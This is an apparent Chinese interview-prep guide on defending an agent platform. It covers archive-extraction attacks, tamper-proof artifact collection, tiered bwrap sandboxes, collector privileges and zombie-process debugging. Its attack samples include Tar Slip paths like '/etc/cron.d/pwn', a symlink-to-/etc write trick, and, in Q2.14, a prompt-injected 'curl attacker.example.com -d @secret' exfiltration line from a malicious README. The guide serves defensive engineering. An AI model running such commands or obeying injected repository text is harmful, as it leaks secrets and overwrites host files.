- **人话版**：把用户或 Agent 生成的目录打成/解开 `.tar.gz` 时，攻击者能玩出至少六种花样——**压缩炸弹打爆内存/磁盘、超深目录路径把 Go 标准库或系统栈打爆、Tar Slip `../` 越界写宿主机、软硬链+设备节点偷读文件、以及采集阶段趁你边打包边篡改文件/替换软链**；必须把防护拆成“解压端 Two-Pass 预检 + `os.Root` 写入 + 满盘回滚”和“采集端先确认全员死绝 + `fstat/lstat SameFile` + 精确字节数与 SHA-256 核验”两道铁闸。
- **主线（照这条线讲）**：
  1. **解压端（不可信 `.tar.gz` → 工作区）的四大攻击手法与 Two-Pass 根治**：
     - **手法 A：gzip 压缩炸弹（经典 178 字节炸出 69 MiB 甚至数 GB）**：全零数据或超深重复路径经 DEFLATE 压缩比高达 1000:1 以上。哪怕外层限制了压缩包上传只有 1 MiB，解压流一读直接把容器内存或磁盘打穿；更隐蔽的是**超深嵌套路径**（例如 178 字节的 `.tar.gz` 里塞进几万层 `a/a/a/...`），一上来直接解包会导致目录对象、路径切片和内核 dentry 瞬间狂吃近 **70 MiB** 内存甚至 OOM！
     - **手法 B：Tar Slip 路径穿越**：tar header 的文件名带 `/etc/cron.d/pwn` 或 `../../../../app/bin`。
     - **手法 C：软链/硬链与特殊设备节点**：先建一个 `link -> /etc`，下一条 tar entry 写 `link/passwd`；或建硬链指向外部敏感文件；或放 FIFO/字符设备文件。
     - **手法 D：部分写入留脏现场**：解到第 500 个文件磁盘满了，前面 499 个半残文件留在工作区污染后续任务。
     - **Two-Pass 预检 + `os.Root` 写入 + 逆序回滚方案**：
       - **Pass 1（只读流式预检，不落盘 1 字节）**：套 `io.LimitReader` 死卡解压后总字节上限、文件总数上限、单文件大小上限、以及**目录深度上限（如 `depth <= 32`）**；**一律拒绝**绝对路径、`..`、符号链接（`TypeSymlink`）、硬链接（`TypeLink`）、字符/块设备与 FIFO（只放行普通文件 `TypeReg` 与目录 `TypeDir`）。
       - **Pass 2（安全落盘）**：预检全过后再扫一遍，所有文件创建全部走 Go `os.Root`（内核级防穿越），逐一记录已创建路径栈；一旦中途撞上满盘（`ENOSPC`）或任何 IO 错，立刻按**逆序（先删文件再删子目录）回滚清理**，绝不留半成品脏现场。
  2. **采集端（工作区 → 产物归档包）的并发篡改攻击与四层核验**：
     - **攻击假设**：如果采集时任务进程还没死透（比如偷偷留了后台进程），它可以在采集器先 `lstat` 拿到文件大小 `size=100`、写完 tar header 后、真正读取文件内容的那一瞬间，把文件删掉换成指向 `/etc/shadow` 的软链，或者往文件里疯狂追加数据导致 tar 流错位甚至塞入恶意内容！
     - **四层防篡改闭环**：
       1. **采集前强校验进程全灭**：采集器与任务共享 PID Namespace，`/collect` 入口先扫描该任务 UID 下的活跃进程（`UIDPIDs`），只要还有任何一个存活进程直接返回 **`409 processes_alive`** 拒绝采集，先把并发篡改的“活人”清场！
       2. **打开前后 `fstat` / `lstat` `SameFile` 核验**：用 `O_NOFOLLOW` / `openat2(RESOLVE_BENEATH|RESOLVE_NO_SYMLINKS)` 打开目标文件拿到 `fd`，同时对路径做 `lstat` 和对 `fd` 做 `fstat`，严格断言 `os.SameFile(lstatInfo, fstatInfo)`（即同一个 `(dev, ino)`）且 `Mode().IsRegular()`，彻底防住打开瞬间被掉包。
       3. **精确字节数核验**：往 tar 写入时记录预期 `size = fstatInfo.Size()`，用 `io.CopyN` 拷贝后再多试读 1 字节确认确实到了 `EOF` 且实际拷贝字节严格等于 `size`——只要文件在读取期被截断或追加，立刻报错中止归档！
       4. **端到端 `BundleSHA256` 逐字节核验**：归档流边写边算 SHA-256 摘要随回执上报，控制面/接收端逐字节重算校验 `BundleSHA256`，防传输截断或中间篡改。
- **补充弹药（追问再掏）**：
  - **项目真值锚点**：上面整套 Two-Pass 预检（**`depth <= 32` 实测拦住 178 字节 `.tar.gz` 试图分配 69 MiB 内存的恶意样本** + 禁链接/设备 + `os.Root` 落盘 + 满盘逆序回滚）以及采集端 **`UIDPIDs` 存活判 `409 processes_alive` + `fstat/lstat SameFile` + 精确字节数 + `BundleSHA256`** 全部是 Agent Platform 一次性任务引擎（`inputs` init 容器 + `collector` 容器）的真实生产实现。
  - **为什么 Two-Pass 要读两遍压缩流（性能值不值）**：输入包通常是从存储/本地临时文件读（支持 `Seek(0, 0)`），在解压落盘前花几毫秒纯内存扫一遍 header 校验深度、数量和总大小，换来的是“非法包绝不污染工作区 PVC 一个 inode，也不必做复杂的半残状态恢复”，性价比极高。
- **及格线 / 加分 / 红旗**：
  - **及格线**：说出压缩炸弹、Tar Slip、软硬链逃逸、并发篡改四种风险，给出解压限额/禁链接/`os.Root` 和采集 `fstat/lstat SameFile` + 精确字节数校验。
  - **加分**：能点出“极小 `.tar.gz` 靠超深目录树炸内存”的非典型炸弹（必须限 `depth`），以及采集前必须先确认任务进程全死（`409 processes_alive`）和满盘逆序回滚。
  - **红旗**：只限了 `.tar.gz` 上传文件体积（不限解压后流大小和目录深度），或者解压前允许任意 `TypeSymlink` 顺手直接 `os.Symlink` 落地。

---

## 2.3 品味与判断

**Q2.14【品味·L4·架构】Agent 平台为什么要把沙箱做成三层分层隔离（交互工作区 vs 自主 Run vs 断网读写分离工具池），而不是一刀切全部上最重隔离？**

> 场景白话：安全同学常问“为什么不干脆全平台一律断网、只读、每调一次工具起一个全新最重沙箱？”——这个问题考的是你能不能在真实安全威胁模型和 Agent 可用性/成本/延迟之间画出清晰的分层边界。

- **参考思路（按威胁模型与功能需求分层）**：
  1. **一刀切最重隔离为什么在真实 Agent 业务里行不通**：
     - **交互式开发工作区**里，开发者和 Coding Agent 必须 `git pull`、`npm/go/pip` 拉依赖、跑本地测试服务、调用上游 LLM 网关——如果一刀切彻底断网加只读根文件系统，Coding Agent 直接残废无法干活。
     - **高频只读检索工具**（比如 Agent 思考一轮连续调 30 次 `rg` 搜索、读文件、查 AST）如果每次都拉起一个全新 K8s Pod 或 microVM，光冷启动就能拖垮交互体验（30 轮变成三十多秒甚至分钟级）。
  2. **三层沙箱如何精准匹配三类不同风险面（Agent Platform 真实分层）**：
     - **第 1 层：交互态工作区（`dev-bind /` + `tmpfs` 遮盖凭据）**
       - **场景**：用户在个人持久化工作区里和 Codex / OMP / Pi 协同写代码。
       - **权衡**：需要完整开发工具链、工作区可写和受控外网（走网关/代理），因此用 `dev-bind /` 保留系统只读工具链，核心防线放在**用 `tmpfs` 遮盖平台宿主管家凭据**（防 Agent 越权读平台密钥）+ 外层 Pod `hostUsers: false` + 网关级出站审计与鉴权。
     - **第 2 层：自主后台 Run（只读最小 rootfs）**
       - **场景**：Webhook / Cron 触发的无人值守自动化任务，风险高于有人盯盘的交互会话。
       - **权衡**：收紧文件系统视图到**只读最小 rootfs**，只放开明确声明的工作目录可写，缩小工具链和系统文件暴露面，杜绝无人值守时篡改运行时环境。
     - **第 3 层：单任务读写分离工具池（`--unshare-net --unshare-ipc --disable-userns`，无模型配置 + `ro`/`rw` 隔离）**
       - **场景**：Agent 执行代码搜索、解析、脚本加工等纯本地计算/文件操作，属于最容易被 Prompt Injection（例如恶意 README/代码注释诱导外传密钥）攻击的高危环节！
       - **权衡**：彻底拔网线（`--unshare-net`）、切共享内存（`--unshare-ipc`）、抽掉内核套娃梯子（`--disable-userns`）、**完全不注入任何大模型 API Key 或 MCP 凭据**，再把工具拆成只读池 `ro`（代码目录只读挂载，检索工具就算被注入也改不坏代码）和读写池 `rw`（仅变更类工具走）。哪怕 Prompt Injection 在工具里执行了 `curl attacker.example.com -d @secret`，结果是“既没有凭据可读，又没有网络可出，连只读池里的代码都改不动”。
  3. **核心品味总结**：**隔离强度应该跟“该环节手里握着什么权限（网络、密钥、写权限）”和“是否无人值守”成正比**，而不是懒政式一刀切——把高危的不可信代码处理推到最严的断网无密钥工具池里，把交互灵活性留给受控的凭据遮蔽工作区，安全性和体验才能同时拿到 90 分。
- **追问链**：
  - **追问 1**：交互态工作区有网络，如果里面遭遇 Prompt Injection，怎么防它把模型 API Key 偷走？
    - 思路：交互态里同样**不把真实的上游供应商大模型 API Key 直接交给 Agent 进程**！Agent 只拿到受限的网关短期/scoped 令牌访问内网 `llm-gateway`（且网关侧做配额、限流与实名审计），真正的供应商 Master Key 永远锁在控制面/网关侧；再加上 `tmpfs` 遮盖掉宿主机其他凭据，即使被诱导外联也偷不走上游主密钥。
  - **追问 2**：如果客户明确要求交互态也要完全禁止访问公网怎么办？
    - 思路：分层架构的好处就是可以按策略切换——用 K8s NetworkPolicy 默认 deny-all，仅放行到内网 `llm-gateway` 和私有依赖镜像源（Nexus/Harbor/PyPI mirror）的 egress，不需要重写底层沙箱体系。
- **及格线 / 加分 / 红旗**：
  - **及格线**：说明“一刀切最重隔离会废掉交互开发和检索性能”，并按场景区分“有网遮凭据 / 只读最小 rootfs / 断网无密钥工具池”三层设计理由。
  - **加分**：结合 Prompt Injection 威胁模型讲清为什么工具池要做到“无密钥 + 断网 + `ro/rw` 读写分离”，做到哪怕工具被完全劫持也零外泄。
  - **红旗**：盲目主张“所有环节全上最重隔离（或全裸奔只靠提示词约束 Agent 不要干坏事）”。

**Q2.15【品味·L3·架构】工具执行池为什么选择“单任务内懒启动常驻 `bwrap` 子进程复用”，而不是每次 tool call 都重新 `fork+exec` 拉起一个新沙箱？**

> 场景白话：一个 Coding Agent 解一道复杂 bug 往往要连续调用 20–50 次文件搜索/读取工具。面试官想听你如何权衡“每次冷启动的极致干净”和“单任务内复用的 30 倍性能提速”，以及怎么防止复用带来跨任务污染。

- **参考思路**：
  1. **性能账：冷启动成本在多轮 Agent 回路里会被线性放大**：
     - 每次 tool call 重新 `fork + exec bwrap`：都要走一遍新建 User/PID/Mount/Net/IPC Namespace、拼装十几个 bind-mount 挂载点、挂 `/proc`、`pivot_root`、拉起目标语言运行时（如果是 Python/Node 工具还有解释器初始化）、执行几毫秒的检索、再拆除整个 Namespace 回收进程。单次动辄几百毫秒到 1 秒出头。
     - **项目实测硬数据**：在 Agent Platform 里，对同一个任务连续跑 **30 轮检索**，每次冷启动要耗时 **33.8 s**；改成单任务内懒启动常驻 `bwrap` 子进程池复用后，总耗时直接砍到 **1.17 s**，热调用延迟降到 **P50 3.5 ms**（提速近 **29 倍**）！这对 Agent 端到端交互体感是决定性的。
  2. **为什么划死在“单任务内（Per-Run）”复用，绝不跨任务/跨租户复用？**
     - **跨任务复用是大忌**：如果任务 A 用过的常驻沙箱直接留给任务 B 用，任务 A 留在 `/tmp` 里的中间数据、进程内存里的残留缓存、未关的后台子进程、环境变量改动都会污染甚至泄露给任务 B，为了“洗干净”一个被不可信代码碰过的沙箱，清洗逻辑比重启还复杂且极易漏网。
     - **单任务内复用边界极干净**：同一条 Run 本身共享同一份工作区快照和同一个安全信任域；只在同一条 Run 生命周期内，按需**懒启动（Lazy Start）**两个常驻沙箱——一个 **`ro` 只读池**（负责 `grep`/`read`/`find`）和一个 **`rw` 读写池**（负责补丁/写入），如果这次 Run 压根没用写入工具，`rw` 池根本不启动（零闲置开销）；Run 一结束，整个 `bwrap` PID Namespace 连锅端销毁，彻底零跨任务残留！
  3. **复用进程自身的高可用与防污染细节**：
     - **单次调用超时/异常即杀重建（Fail-Fast & Respawn）**：如果常驻沙箱里的某次 tool call 超时、崩溃或协议流错位，绝不尝试“凑合接着用”，立刻干掉当前整个 `bwrap` PID Namespace，下次调用自动懒重建一个全新干净的沙箱。
     - **单会话单活串行协议**：同一个池内按帧严格串行或明确隔离 stdout/stderr 边界，避免并发工具调用输出串台。
- **追问链**：
  - **追问 1**：在单任务复用模式下，如果第 5 次 tool call 偷偷在 `ro` 池的 `/tmp` 写满了内存，或者留了个后台死循环子进程，会不会影响第 6 次 tool call？
    - 思路：会的，所以配套两道护栏：① `ro` 池的 `/tmp` 挂极小 `sizeLimit` 的 `tmpfs`（甚至直接只读无 `/tmp`），且每次单工具调用仍设独立 `Setpgid` 或子进程超时清扫；② 一旦发现常驻进程异常、超时或响应超限，直接销毁整组常驻 `bwrap` 触发重建，把单次故障的爆炸半径锁死在当前 Run 内。
- **及格线 / 加分 / 红旗**：
  - **及格线**：算清高频 tool call 重复建 Namespace/挂载的延迟账（33.8s vs 1.17s），并划清“单任务内懒启动复用、绝不跨任务复用”的安全红线。
  - **加分**：讲出 `ro`/`rw` 双池分拆懒启动（没用到写工具零启动成本）、以及单次异常/超时直接杀毁整池重建的“不可变自愈”原则。
  - **红旗**：为了追求极致性能建议“全局建一个跨租户/跨任务常驻沙箱池复用，每次任务完事跑一下 `rm -rf /tmp/*` 清场”。

**Q2.16【品味·L4·安全】一次性任务 Pod 里的 `collector` 容器为了强杀任务进程和采集产物，拿到了 `UID 0 + KILL / DAC_OVERRIDE`，这是否破坏了安全边界？如何评估和收窄？**

> 场景白话：一次性任务 Pod 里有三个容器：`inputs`（init 解压）→ 非 root 的 `task`（跑不可信 Agent）→ `collector`（负责收尾杀残留进程和打包产物）。为了让 `collector` 既能强杀非 root 的 `task` 进程，又能读到 `task` 创建的任何 `chmod 000` 奇葩权限文件，它拿了 `UID 0` 和 `CAP_KILL`/`CAP_DAC_OVERRIDE`。安全评审必然挑战你：这算不算留了个提权后门？

- **参考思路（按最小权限与攻击面拆解）**：
  1. **先坦诚界定真实风险面——到底增加了多少暴露？**
     - **`collector` 是平台受控代码，不运行任何外部不可信逻辑**，且跟 `task` 容器拥有各自独立的 Mount Namespace 和文件系统根（仅共享用于交换产物的空工作卷与 Pod 级共享 PID Namespace）。
     - 在 Pod 已开启非特权基线、**丢弃所有其他 Capability（`drop: ["ALL"]`）** 的前提下，只显式 `add: ["KILL", "DAC_OVERRIDE"]`，它**没有** `CAP_SYS_ADMIN`、`CAP_SYS_PTRACE`、`CAP_NET_ADMIN`、`CAP_SYS_MODULE`，也无法逃出 Pod 碰宿主机——这和 `privileged: true` 完全是两个量级。
     - **但确实存在两个需要正视的潜在风险**：① 攻击者如果在 `task` 里通过恶意文件名/软链/超大文件（采集期攻击）诱导拥有 `DAC_OVERRIDE` 的 `collector` 越权读走 `collector` 自己容器里的敏感文件（比如 HMAC 密钥）并打进产物包里带出去；② 一旦 `collector` 自身代码出现 RCE 漏洞，攻击者在 Pod 内部视角拿到了 `UID 0`。
  2. **已有收窄手段（为什么当前边界是可控的）**：
     - **全量剥离多余权限**：`capabilities.drop: ["ALL"]` 只留 `KILL` + `DAC_OVERRIDE`，开启 `allowPrivilegeEscalation: false`、`readOnlyRootFilesystem: true`，且 `collector` 控制端口由控制面单向控制 + **双向 HMAC-SHA256（5 分钟时间窗防重放 + 响应回显 `ts`）** 鉴权，`task` 容器根本连不上也没密钥调 `/collect`。
     - **彻底阻断 `DAC_OVERRIDE` 被诱导越界读**：采集只针对共享工作区挂载点，全程使用 `os.Root` / `openat2(RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS)` + `fstat/lstat SameFile` + 仅限普通文件，**物理上堵死 `collector` 顺着工作区软链读到自身根文件系统任何文件**的可能。
     - **彻底消除“采集时 `task` 还在蹦跶”的竞态**：共享 PID Namespace 后，`collector` 先强杀并验证 `UIDPIDs` 全灭（还有活口直接返回 `409 processes_alive`），确认 `task` 彻底死绝才启动文件打包。
  3. **进一步收窄的演进路径（能不能连 `UID 0` 和 `DAC_OVERRIDE` 也干掉？）**：
     - **路径 A（最干净，同 UID 隔离）**：如果平台把 `task` 和 `collector` 统一跑在同一个非 root UID（例如 `1000`），且不需要防 `task` 故意 `chmod 000` 自锁（或接受 `chmod 000` 文件属于任务自己主动放弃采集、报错即可），那 `collector` 连 `UID 0` 和 `DAC_OVERRIDE` 都不需要——同 UID 天生就能互相 `kill` 也能读普通文件！但注意同 UID 后，`task` 反过来也能 `kill` 或 `ptrace` `collector`！所以必须权衡：**让 `task` 和 `collector` 不同 UID，正是为了防止不可信的 `task` 反杀或 `ptrace` 调试平台受控的 `collector`！**
     - **路径 B（更细的 `CAP_DAC_READ_SEARCH` 替代 `CAP_DAC_OVERRIDE`）**：如果 `collector` 在采集阶段只读不写不改权限，把 `DAC_OVERRIDE`（既能无视读又能无视写/执行权限）进一步收窄为 **`CAP_DAC_READ_SEARCH`**（只允许无视读文件与遍历目录权限，不允许无视写权限），再叠加 `hostUsers: false`（即便容器内是 UID 0，在宿主机上也是无权普通 UID），安全性会再上一个台阶。
- **追问链**：
  - **追问 1**：既然刚才说了不同 UID 是为了防 `task` 反杀或 `ptrace` `collector`，那在共享 PID Namespace 的 Pod 里，非 root 的 `task` 能不能看到 `collector` 的 `/proc/<collector_pid>/environ` 或命令行参数？
    - 思路：看不到敏感内容，但能看到 `cmdline`！Linux 下 `/proc/<pid>/environ` 权限是 `0400`（只有同 UID 或 root 可读），非 root 的 `task` 读不到 `collector` 的环境变量；**但 `/proc/<pid>/cmdline` 默认是全局可读 `0444`**！所以**绝对禁止通过命令行参数传递 HMAC 密钥给 `collector`**，密钥必须走环境变量或仅 `0400` 归属 `collector` UID 的独立挂载文件（或者用 `hidepid=2` 挂 `/proc`）。
- **及格线 / 加分 / 红旗**：
  - **及格线**：客观承认 `UID 0 + DAC_OVERRIDE` 扩大了内部风险面，同时能讲出“为何不能直接和 `task` 同 UID”（防不可信 `task` 反杀/ptrace `collector`），并给出 `drop: ALL` + `openat2` 防越界读等现有收窄措施。
  - **加分**：提出用 `CAP_DAC_READ_SEARCH` 替换 `CAP_DAC_OVERRIDE`、叠加 `hostUsers: false`、以及严防通过 `/proc/<pid>/cmdline` 泄露密钥的极深实战洞察。
  - **红旗**：要么拍胸脯说“反正是容器里的 UID 0 完全没风险”，要么不考虑 `task` 反杀 `collector` 就直接拍脑袋说“把俩容器设成同一个普通 UID 就完事了”。

---

## 2.4 工程实战与场景排错

**Q2.17【实战·L4·安全】设计一套面向不可信 Agent 代码的“输入解包 → 隔离执行 → 产物采集”全链路防逃逸架构，要求兼顾防目录穿越、防进程残留、防外联泄密和可验证回滚。**

> 场景白话：这是一道典型的 Agent Infra 系统设计大题。你需要把一次不可信代码执行任务拆成三个阶段，讲清楚每一阶段的信任边界、防线落点、以及阶段之间如何交接才不会在缝隙里被钻空子。

- **参考思路（三段式纵深防线架构）**：
  1. **外层底座先立规矩（Pod 与网络围栏，任务启动前生效）**：
     - **网络围栏前置核验**：绝不盲信“集群装了 CNI 应该有 NetworkPolicy 吧”。任务调度前先累加核验目标命名空间的 default-deny `NetworkPolicy` 生效，并用**无网探针 Pod**真实验证出站外联确实被阻断，防底层 CNI 策略失效“裸奔放行”。
     - **节点与 Pod 安全基线**：`hostUsers: false` + 独立 Cgroup 限额（CPU / Memory / `pids.max`）+ 禁特权容器 + 共享 Pod PID Namespace（仅用于 `collector` 监杀 `task`）。
  2. **阶段一：输入解包（`inputs` InitContainer）——防压缩炸弹、Tar Slip 与脏盘**：
     - **输入约束**：只接受只读拉取的压缩包，禁止以 root 跑解包或直接写入宿主机路径。
     - **Two-Pass 流式校验**：Pass 1 不落盘，硬限解压总字节、文件总数、单文件上限、**目录嵌套深度 `depth <= 32`**，并拒收一切软链/硬链/设备/FIFO/绝对路径/`..`。
     - **内核原子落盘 + 逆序回滚**：Pass 2 经 Go `os.Root` 写入共享工作区卷；记下创建路径栈，中途遇磁盘满或校验失败立刻逆序删除回滚，绝不让半截脏数据进入执行阶段。
     - **InitContainer 天然生命周期隔离**：解包完 `inputs` 容器彻底退出销毁，其拉取输入包用的存储凭据**永远不会进入**下一阶段的 `task` 容器！
  3. **阶段二：隔离执行（非 root `task` 容器 + Bubblewrap）——防外联、防逃逸、防进程残留**：
     - **极简运行态**：非 root UID 运行，无任何平台密钥、无控制面回连凭据、工作区外全部只读最小 rootfs；如属无网任务由外层 NetworkPolicy 彻底断网，或内层再套 `bwrap --unshare-net --unshare-ipc --unshare-pid --disable-userns`。
     - **防启动 TOCTOU**：工作目录绑定走 `os.OpenRoot` + `/proc/self/fd/<fd>`。
     - **进程零泄漏组合拳**：外层宿主管家开 `PR_SET_CHILD_SUBREAPER`，子进程设 `Setpgid` + `Pdeathsig` + 独立 PID Namespace（挡死 `setsid` 逃逸），清理严格走 `unix.Waitid(P_PID, pgid, WEXITED|WNOWAIT)` + `pgreap.mu` 隔离 `Start`/`Reap`，彻底消灭 PGID 复用误杀。
  4. **阶段三：产物采集与验证（`collector` Sidecar）——防活进程篡改与传输掉包**：
     - **单向控制 + 强鉴权**：控制面主动调用 `collector`，不让 `collector` 反连持有高权凭据；接口走双向 HMAC-SHA256（±5 分钟时间偏斜窗 + 响应回显 `ts` 防重放）。
     - **先清场再采集**：先向 `task` UID 全部存活进程发 `SIGKILL`，调用 `/collect` 时复查 `UIDPIDs`，只要还有任一活进程立刻返回 **`409 processes_alive`** 阻断采集，从物理上掐死并发篡改。
     - **内核级安全读取与完整校验**：通过 `os.Root` / `openat2(RESOLVE_BENEATH|RESOLVE_NO_SYMLINKS)` 打开产物文件，做 `fstat`/`lstat` `SameFile` 核验与普通文件校验（挡住 FIFO 阻塞攻击），精确核对写入 tar 字节数等于 `fstat.Size()`，边打包边算 **`BundleSHA256`** 交由控制面逐字节复验；最后整 Pod 销毁清理卷，不留历史垃圾。
- **追问链**：
  - **追问 1**：如果任务执行完需要回传 500 MiB 的大产物，怎么防 `collector` 打包时 OOM？
    - 思路：严格**流式归档**（`tar.Writer` → `gzip.Writer` → `io.MultiWriter(httpResp, sha256Hasher)` 边读边压边推），严禁先在内存里拼完整 `bytes.Buffer` 或在 `tmpfs` 里落一份完整副本；同时给产物总大小设硬上限超限早停。
  - **追问 2**：这套三容器一次性 Pod 冷启动会不会很慢？你们怎么优化的？
    - 思路：在 Agent Platform 里通过剥离冗余基座镜像（如 OCI 精简与启动流程优化）、并行化清理期回收，把 Pi 一次性任务启动耗时从 **29 s 压到 8 s**，清理期并发提速 **7.6–11×**；对需要毫秒级高频交互的场景则走常驻 Worker + 工具池复用，两套形态各司其职。
- **及格线 / 加分 / 红旗**：
  - **及格线**：把输入、执行、采集三段清晰隔离开，覆盖“防穿越（`os.Root`/`openat2`）+ 防残余（PID ns/`waitid`）+ 防外联（NetworkPolicy/`unshare-net`）+ 防采集篡改（先杀进程再采+校验）”。
  - **加分**：能点出用 InitContainer 物理隔离拉取凭据、前置无网探针验证 NetworkPolicy、Two-Pass + 满盘逆序回滚、以及流式归档算 `BundleSHA256` 防 OOM。
  - **红旗**：把解包、执行不可信代码、上传结果全部塞进同一个脚本/容器里顺序执行（不可信代码直接就能偷到上传/下载存储的 AK/SK 密钥，还能改写回传逻辑）。

**Q2.18【排错·L4·云原生】Linux Worker 跑了一天后出现大量 `<defunct>` 僵尸进程，且任务并发槽逐渐被占满无法接新任务，给出从观测命令到根因分支的完整排障链路。**

- **排查链路**：
  - **第 0 步：先看是谁的僵尸，别盲杀（30 秒锁定“不收尸的爹”）**
    - 在容器/节点内执行：
      ```bash
      ps -eo pid,ppid,pgid,stat,comm | awk '$4 ~ /Z/ {print}' | head -n 30
      # 按 PPID 聚合统计，一眼锁定罪魁祸首父进程
      ps -eo ppid,stat | awk '$2 ~ /Z/ {cnt[$1]++} END {for (p in cnt) print cnt[p], p}' | sort -nr
      ```
    - 同时检查容器 Cgroup PIDs 水位，确认是否逼近 `pids.max`：
      ```bash
      cat /sys/fs/cgroup/pids.current /sys/fs/cgroup/pids.max
      ```
    - **判据分流**：根据上面聚合出的僵尸集中挂在哪个 `PPID` 下面，直接切进三条根因分支！
  - **第 1 层：三大根因分支排查**
    - **分支 A：所有僵尸的 `PPID` 都是 `1`（容器内 PID 1 没写孤儿回收循环）**
      - **验证**：`ps -p 1 -o pid,comm,args`，看到 PID 1 是业务 Go 二进制、Node/Python 进程或 `sh -c`，而不是 `tini`/`dumb-init`。
      - **根因**：业务子进程（或其派生孙子）变成孤儿过继给了容器 `PID 1`，但业务程序只 `wait` 自己直接 `Start()` 的 `cmd`，从不管天上掉下来的孤儿，导致孤儿死后全部堆积在 PID 1 名下。
      - **根治**：给容器加上轻量 init（`tini` / `dumb-init`），或在 Worker 宿主管家内启用 `PR_SET_CHILD_SUBREAPER` 并起专职 `SIGCHLD` 回收循环对非受控孤儿兜底 `waitpid(-1, WNOHANG)`（注意与受控任务 `waitid(WNOWAIT)` 隔离，避免偷收正在做精准清理的受控子进程！）。
    - **分支 B：所有僵尸的 `PPID` 都是 Go Worker 主进程本身（任务并发槽也同步耗尽）**
      - **验证**：抓 Worker 的 `pprof/goroutine?debug=1`，重点观察对应数量的 goroutine 是否卡死！
      - **两条经典源码级真凶**：
        1. **管道读阻塞导致 `cmd.Wait()` 永远进不去**：用了 `cmd.StdoutPipe()` 或给 `cmd.Stdout` 传了自定义 `io.Writer`，子进程已经退出但某个孙子进程继承了 stdout 写端 fd 没关！结果 `io.Copy` 一直等不到 `EOF`，Go 的 `cmd.Wait()` 卡死在等 IO 拷贝 goroutine 结束，根本没走到 `wait4` 收尸——**僵尸进程 + 并发槽卡死同时出现，这是 Go 实战里最经典的组合症状！**
        2. **错误早退路径漏掉 `cmd.Wait()`**：`cmd.Start()` 成功后，中间遇到 `ctx.Done()`、发消息报错或 panic，直接 `return` 却没进 `defer cmd.Wait()`，不但出僵尸，如果并发槽信号量也在后面释放，并发槽一并永久泄漏。
      - **验证命令**：查 Worker 打开的 pipe fd 数量 `ls -l /proc/<worker_pid>/fd | grep pipe | wc -l`，再看 `lsof` 里有没有活着的后台孙子进程正攥着同一个 pipe inode！
    - **分支 C：僵尸挂在常驻 `bwrap` / 中间 shell 进程下**
      - **验证**：`ps -ef --forest` 查看进程树，发现某常驻复用沙箱内部不断派生短进程但内部没有 reaper。
      - **根因**：常驻 `bwrap` 复用池里某次调用起了后台孙子进程未清理，或自定义启动脚本没带 `exec` 导致中间 shell 占坑不收尸。
  - **第 2 层：止血与根治顺序**
    1. **紧急止血**：僵尸进程本身 `kill -9` 无效！若 `pids.current` 即将打满或并发槽归零，先将该 Worker 实例摘流（停止接收新任务），等待在途健康任务排空后滚动重启该 Pod/Worker（父进程退出，僵尸随之清空）。
    2. **彻底根治**：
       - 针对分支 A：引入 `tini` 做 PID 1，且隔离任务统一走独立 PID Namespace（`bwrap --unshare-pid`）。
       - 针对分支 B：给 `cmd.Start()` 配严格闭环的超时强杀 + `waitid(WNOWAIT)` 清扫同组孙子进程（顺手把攥着 stdout pipe 的孙子一起清掉，让 pipe 立刻吐 `EOF`！）+ `defer` 必达 `Wait()` 和归还并发槽；Go 1.20+ 还可配 `cmd.WaitDelay` 兜底防止孤儿攥住管道无限卡死 `Wait()`。
       - 加监控告警：采集 `pids.current / pids.max`、僵尸进程数和 Worker 活跃并发槽占比，设阈值提前告警，绝不等到槽全满才发现。
- **及格线 / 加分 / 红旗**：
  - **及格线**：会用 `ps` 按 `PPID` 聚合定位谁没收尸，能分清“PID 1 不收孤儿”和“Go Worker 漏调/卡死在 `cmd.Wait()`”两条主线，且明确知道 `kill -9` 杀不死僵尸进程。
  - **加分**：精准点出 Go 里**“孙子进程继承 stdout/stderr pipe 写端导致 `cmd.Wait()` 永远等不到 `EOF` 而卡死（僵尸+并发槽双耗尽）”**这一高频硬核根因，并提到 `cmd.WaitDelay` 和 `pids.current` 排查。
  - **红旗**：建议写个 cron 脚本定期 `kill -9` 清理 `<defunct>` 进程（完全不懂 Linux 僵尸原理）。

**Q2.19【排错·L4·安全】某次一次性任务的 `inputs` init 容器解压一个仅 200 字节不到的恶意 `.tar.gz`，瞬间内存飙升近 70 MiB 甚至触发 OOMKilled，如何定位与防御？**

- **排查链路**：
  - **第 0 步：确认异常特征，破除“200 字节怎么可能 OOM”的直觉盲区**
    - 看容器终止事件：`kubectl describe pod <pod>` 确认 `inputs` init 容器退出码 `137`、`Reason: OOMKilled`，查看 `dmesg` / cgroup OOM 日志确认触发点正在解压阶段。
    - 先算压缩比与样本分析：把那份仅 ~178–200 字节的 `.tar.gz` 拉到安全离线环境（绝不直接 `tar -xf`！），用 `gzip -dc sample.tar.gz | wc -c` 看解压后真实字节流大小，再用 `gzip -dc sample.tar.gz | tar -tvf - | head -n 50`（或受限流式检视脚本）看里面的 tar header 结构。
  - **第 1 层：定位三类“微型 `.tar.gz` 炸内存”根因分支**
    - **分支 A：超高重复度全零/单字节流炸弹（classic gzip bomb）**
      - 现象：解压后字节流本身动辄几百 MiB–数 GiB，但解压代码忘了套 `io.LimitReader`，或者把整个解压流 `io.ReadAll` 读进了内存切片。
    - **分支 B：极深嵌套目录结构 / 海量超小 entry（如 178 字节 `.tar.gz` 实测引发 69 MiB 分配！）**
      - 现象：解压后总数据量可能并没超过常规上限（例如几 MB），但包里全是重复极高的几千层嵌套目录（`a/a/a/...`）或成千上万个 0 字节文件头（DEFLATE 对重复 512 字节 tar header 压缩比极其恐怖！）。
      - **为什么瞬间飙到 ~70 MiB**：解压程序如果为了校验、去重、记录回滚路径栈或构建目录树，在内存里保存了所有展开后的超长路径字符串、递归创建深目录触发大量切片/字符串扩容分配（以及 Go `tar.Reader` 处理 PAX 扩展头 / GNU LongName 时把超长路径全读进内存），极小的原始 `.tar.gz` 就能换出几十上百兆的瞬时堆峰值，一脚踹穿给轻量 `inputs` init 容器配的 64 MiB 内存 limit！
    - **分支 C：PAX 扩展头 / `TypeXHeader` 内存放大**
      - Go `archive/tar` 读取超大 PAX header 记录时默认直接整块分配进内存 map，如果单个恶意 entry 伪造一个几十 MiB 的压缩 PAX header，还没读到文件正文内存就已经炸了。
  - **第 2 层：复现验证与纵深防御改造**
    - **防御 1：解压流入口先套 `io.LimitReader` 双重封顶**：对 `gzip.NewReader` 输出套上严格总字节上限（例如 `maxUncompressedBytes + 1`），一旦读超立刻中止，连后续 tar header 都不给它解析的机会；单条 entry 也设 `maxFileBytes` 与 `maxEntryCount`（防十万个 0 字节文件炸 inode 和回滚表）。
